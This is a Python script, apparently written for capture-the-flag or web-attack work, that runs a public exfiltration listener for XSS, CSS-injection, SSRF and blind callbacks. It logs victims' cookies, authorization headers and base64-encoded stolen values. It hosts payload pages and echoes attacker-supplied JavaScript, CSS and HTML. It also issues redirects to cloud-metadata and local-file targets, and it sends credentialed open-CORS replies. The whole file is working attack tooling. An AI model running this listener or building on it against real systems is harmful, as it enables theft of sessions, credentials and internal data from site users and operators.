#!/usr/bin/env python3
"""Catch-all listener for XSS / CSS / SSRF / blind callbacks. Stdlib only.

    python3 exfil_server.py 8000
    cloudflared tunnel --url http://localhost:8000        # public HTTPS URL for the bot

Logs every request (method, path, decoded query, interesting headers, body) and tries to
base64-decode parameter values. Always answers 200 with CORS open.

Special paths:
    /www/<file>            serve a file from ./www next to this script (payload pages, xss.js)
    /r?to=<url>&c=302      redirect (SSRF redirect tricks: to=http://169.254.169.254/, to=file:///flag)
    /sleep?s=5             answer after s seconds (timing oracles, hold-open @import)
    /status/418            answer with that status code
    /img                   1x1 gif
    /css?b=<css>           echo b as text/css   /js?b=<js> as javascript   /html?b=<html>
"""
import base64
import binascii
import os
import sys
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.parse import parse_qs, urlsplit

HERE = os.path.dirname(os.path.abspath(__file__))
WWW = os.path.join(HERE, "www")
GIF = base64.b64decode("R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7")
TYPES = {".html": "text/html", ".js": "application/javascript", ".css": "text/css",
         ".svg": "image/svg+xml", ".json": "application/json", ".xml": "application/xml",
         ".dtd": "application/xml-dtd", ".txt": "text/plain"}
SHOW = ("cookie", "referer", "origin", "user-agent", "x-forwarded-for", "authorization", "content-type", "host")


def try_b64(v):
    try:
        raw = base64.b64decode(v + "=" * (-len(v) % 4), altchars=b"-_", validate=True)
        txt = raw.decode()
        return txt if len(v) >= 8 and txt.isprintable() else None
    except (binascii.Error, UnicodeDecodeError, ValueError):
        return None


class H(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"

    def _send(self, code=200, body=b"ok", ctype="text/plain", extra=None):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Access-Control-Allow-Origin", self.headers.get("Origin") or "*")
        self.send_header("Access-Control-Allow-Credentials", "true")
        self.send_header("Access-Control-Allow-Headers", "*")
        self.send_header("Access-Control-Allow-Methods", "*")
        self.send_header("Cache-Control", "no-store")
        for k, v in (extra or {}).items():
            self.send_header(k, v)
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(body)

    def _log(self, body):
        u = urlsplit(self.path)
        q = parse_qs(u.query, keep_blank_values=True)
        print(f"\n[{time.strftime('%H:%M:%S')}] {self.client_address[0]} {self.command} {self.path}", flush=True)
        for k, vs in q.items():
            for v in vs:
                dec = try_b64(v)
                print(f"    ?{k} = {v}" + (f"\n       b64 -> {dec}" if dec else ""), flush=True)
        for k, v in self.headers.items():
            if k.lower() in SHOW:
                print(f"    {k}: {v}", flush=True)
        if body:
            txt = body.decode(errors="replace")
            print(f"    body ({len(body)}): {txt[:4000]}", flush=True)
            dec = try_b64(txt.strip())
            if dec:
                print(f"       b64 -> {dec}", flush=True)
        return u, q

    def _handle(self):
        n = int(self.headers.get("Content-Length") or 0)
        body = self.rfile.read(n) if n else b""
        u, q = self._log(body)
        g = lambda k, d="": q.get(k, [d])[0]  # noqa: E731
        p = u.path
        if p.startswith("/www/"):
            f = os.path.realpath(os.path.join(WWW, p[5:]))
            if f.startswith(WWW + os.sep) and os.path.isfile(f):
                with open(f, "rb") as fh:
                    return self._send(200, fh.read(), TYPES.get(os.path.splitext(f)[1], "application/octet-stream"))
            return self._send(404, b"no such file")
        if p == "/r":
            return self._send(int(g("c", "302")), b"", extra={"Location": g("to", "/")})
        if p == "/sleep":
            time.sleep(float(g("s", "3")))
            return self._send(200, g("b").encode(), g("t", "text/css"))
        if p.startswith("/status/"):
            return self._send(int(p.split("/")[2] or 200), b"status")
        if p == "/img":
            return self._send(200, GIF, "image/gif")
        if p in ("/css", "/js", "/html"):
            return self._send(200, g("b").encode(), {"/css": "text/css", "/js": "application/javascript", "/html": "text/html"}[p])
        return self._send(200, b"ok")

    do_GET = do_POST = do_PUT = do_DELETE = do_PATCH = do_HEAD = _handle

    def do_OPTIONS(self):
        self._send(204, b"")

    def log_message(self, *a):
        pass


if __name__ == "__main__":
    port = int(sys.argv[1]) if len(sys.argv) > 1 else 8000
    print(f"listening on 0.0.0.0:{port}  (www dir: {WWW})")
    ThreadingHTTPServer(("0.0.0.0", port), H).serve_forever()
